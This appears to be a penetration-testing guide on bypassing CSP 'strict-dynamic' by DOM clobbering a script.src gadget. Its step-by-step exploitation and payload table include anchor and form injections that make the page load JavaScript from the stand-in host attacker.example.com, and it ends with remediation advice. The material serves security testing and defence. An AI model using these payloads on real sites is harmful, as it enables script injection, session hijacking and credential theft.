# CSP strict-dynamic Bypass via DOM Clobbering (script.src Gadget)

## Overview

DOM clobbering bypasses CSP `strict-dynamic` by exploiting gadgets in nonced scripts using clobberable properties to set `script.src`. `strict-dynamic` → scripts dynamically loaded by nonced script auto-trusted. If nonced script reads from DOM (`ehy.codeBasePath`) to construct script URL, attacker with HTML injection clobbers that property → redirects script load to attacker URL.

No `<script>` injection, no nonce, no `unsafe-inline`, no `unsafe-eval` — only HTML injection + gadget in existing nonced script.

**Severity:** P2 — CSP bypass enabling arbitrary script execution; equivalent to stored XSS when chained with persistent HTML injection.

---

## Indicators of Vulnerability

- CSP `script-src` has `strict-dynamic` with `nonce-`:
  ```
  Content-Security-Policy: script-src 'nonce-abc123' 'strict-dynamic'
  ```
- App allows arbitrary HTML but blocks `<script>` directly
- Nonced script reads DOM-accessible property to build script URL:
  ```javascript
  var ehy = window.ehy || {};
  var script = document.createElement('script');
  script.src = ehy.codeBasePath + '/utils.js';  // clobberable sink
  document.body.appendChild(script);
  ```
- Common clobberable gadget patterns:
  ```javascript
  script.src = obj.path + '/file.js'
  document.createElement('script').src = window.config.url
  ```

---

## Exploitation

### Step 1 — Confirm strict-dynamic

```bash
curl -sI https://target.example.com | grep -i content-security-policy
```

Look for: `script-src 'strict-dynamic' 'nonce-...'`.

### Step 2 — Find HTML injection point

- Reflected params rendered into HTML body
- User-generated content (comments, profile fields)
- Any input appearing unescaped in source

### Step 3 — Find clobberable gadget

**Automated (DOM Invader in Caido Browser):**

1. Enable DOM Invader → enable DOM clobbering detection
2. Reload — canaries injected, sinks monitored
3. Look for `script.src` sink containing `domclobbering` prefix
4. Sink value reveals property names: `domclobbering_ehy_codeBasePath_<canary>` → gadget is `window.ehy.codeBasePath`

**Manual:** Review all nonce-loaded scripts; search for property lookups in `script.src` assignments.

### Step 4 — DOM Clobbering Primitives

Two elements with same `id` → `HTMLCollection`; `name` on second element accessible via `collection.name`:

```html
<a id=x><a id=x name=y href="VALUE">
```
- `window.x` → `HTMLCollection`
- `window.x.y` → href of second anchor → `"VALUE"`

### Step 5 — Construct Payload

**Data URL variant** (simpler; needs CSP to allow `data:` in script-src):

```html
<a id=ehy><a id=ehy name=codeBasePath href=data:,alert(1)//>
```

Resolves:
```
script.src = "data:,alert(1)//" + "/utils.js" = "data:,alert(1)///utils.js"
```
`///utils.js` treated as comment in `data:` context.

**HTTP URL variant** (more reliable):

```html
<a id=ehy><a id=ehy name=codeBasePath href="//attacker.example.com/xss/xss.js?">
```

Resolves:
```
script.src = "//attacker.example.com/xss/xss.js?" + "/utils.js"
           = "//attacker.example.com/xss/xss.js?/utils.js"
```
`?` moves appended `/utils.js` into query string — exploit URL valid.

### Why CSP Trusts Injected Script

1. Parent script has valid nonce → `strict-dynamic` trusts it
2. Parent generates child `<script src="attacker.example.com/xss.js">` dynamically
3. `strict-dynamic` propagates trust from nonce-bearing parent to dynamically-created scripts
4. Child executes without own nonce

---

## Payload Table

| Depth | Property | Payload |
|-------|----------|---------|
| 1-level | `window.x` | `<a id=x href="//attacker.example.com/xss.js?">` |
| 2-level | `window.x.y` | `<a id=x><a id=x name=y href="//attacker.example.com/xss.js?">` |
| 2-level (form) | `window.x.y` | `<form id=x><output name=y>//attacker.example.com/xss.js?</output></form>` |

---

## Validation

**PoC chain:**

1. Inject anchor payload into HTML injection point
2. Nonced script evaluates `ehy.codeBasePath`
3. DOM clobbering resolves to attacker URL
4. `script.src` → `//attacker.example.com/xss.js?/utils.js`
5. Browser fetches + executes attacker script under page origin
6. CSP bypassed — no nonce, no `unsafe-inline`, no `unsafe-eval`

**Impact:** Full arbitrary JS on target origin. Enables session hijacking, credential theft, CSRF.

---

## Key Takeaways

- `strict-dynamic` doesn't protect against DOM clobbering — expands attack surface by trusting dynamically created scripts
- Gadget lives in nonced script, not attacker content — attacker only needs to influence property value
- DOM Invader (Caido) automates clobberable sink detection; manual review of nonced scripts = fallback
- `data:` variant needs CSP to not restrict `data:` in `script-src`; HTTP `?` trick more universally reliable
- Only specific HTML elements support clobbering: `<a>`, `<form>`, `<img>`, `<output>`, `<embed>`
- Same `id` dual anchors → `HTMLCollection`; `name` on second provides nested property
- DOM Invader clobbering detection may break target site — test on specific pages
- Remediation: avoid reading DOM properties to construct script URLs; use `trusted-types` to lock down script URL assignment
